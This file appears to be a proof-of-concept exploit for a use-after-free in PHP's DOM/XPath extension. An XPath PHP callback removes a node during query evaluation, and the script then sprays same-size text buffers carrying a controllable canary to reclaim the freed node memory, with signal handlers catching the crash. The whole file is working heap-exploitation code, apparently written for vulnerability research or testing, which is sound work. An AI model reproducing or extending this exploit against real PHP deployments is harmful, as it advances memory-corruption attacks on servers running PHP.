<?php
error_reporting(0);

// SIGSEGV will occur after reclaim because reclaimed content buffer
// has garbage at _private (offset 0-7) which php_dom_create_object dereferences.
// Use throw-from-signal-handler to escape the crashing code path.
if (function_exists('pcntl_async_signals')) pcntl_async_signals(true);
if (function_exists('pcntl_signal')) {
    pcntl_signal(SIGSEGV, function() { throw new Error('sig'); });
    pcntl_signal(SIGBUS,  function() { throw new Error('sig'); });
}
register_shutdown_function(function() { exit(0); });

$canary_hex = getenv('RECLAIM_CANARY');
$canary = ($canary_hex && strlen($canary_hex) > 0) ? hex2bin($canary_hex) : "\x41\x42\x43\x44";
$canary_len = strlen($canary);

for ($i = 0; $i < $canary_len; $i++) {
    if ($canary[$i] === "\x00") {
        fwrite(STDERR, "[-] canary has null byte, skipping\n");
        exit(0);
    }
}

// 127-byte content: xmlStrdup allocates 128 bytes -> bin-128 (same as xmlNode)
// Canary placed at offset 8 (xmlNode.type position = access_offset)
$content = str_repeat("\x01", 127);
for ($i = 0; $i < $canary_len; $i++) {
    $content[8 + $i] = $canary[$i];
}

$doc = new DOMDocument();
$doc->loadXML('<root><a><x>1</x></a><b><x>2</x></b><c><x>3</x></c></root>');
$root = $doc->documentElement;

// Pre-create text nodes in a separate doc for content spraying
$spray_doc = new DOMDocument();
$spray_doc->loadXML('<s/>');
$spray_el = $spray_doc->documentElement;
$spray_nodes = [];
for ($i = 0; $i < 50; $i++) {
    $n = $spray_doc->createTextNode("x");
    $spray_el->appendChild($n);
    $spray_nodes[] = $n;
}

$xpath = new DOMXPath($doc);
$xpath->registerNamespace('php', 'http://php.net/xpath');
$xpath->registerPHPFunctions(['trigger_uaf']);

$call_count = 0;

function trigger_uaf($nodes) {
    global $root, $call_count, $content, $spray_nodes;
    $call_count++;

    if ($call_count == 2) {
        $a = $root->firstChild;
        $root->removeChild($a);
        unset($a);

        for ($i = 0; $i < count($spray_nodes); $i++) {
            $spray_nodes[$i]->nodeValue = $content;
        }
        fwrite(STDERR, "[+] sprayed " . count($spray_nodes) . " content buffers (bin-128)\n");
    }
    return "1";
}

fwrite(STDERR, "[*] 22554 XPath callback UAF reclaim PoC\n");
try {
    @$xpath->query('//x[php:functionString("trigger_uaf", .)]');
} catch (Throwable $e) {
    fwrite(STDERR, "[+] caught crash via signal handler\n");
}
exit(0);
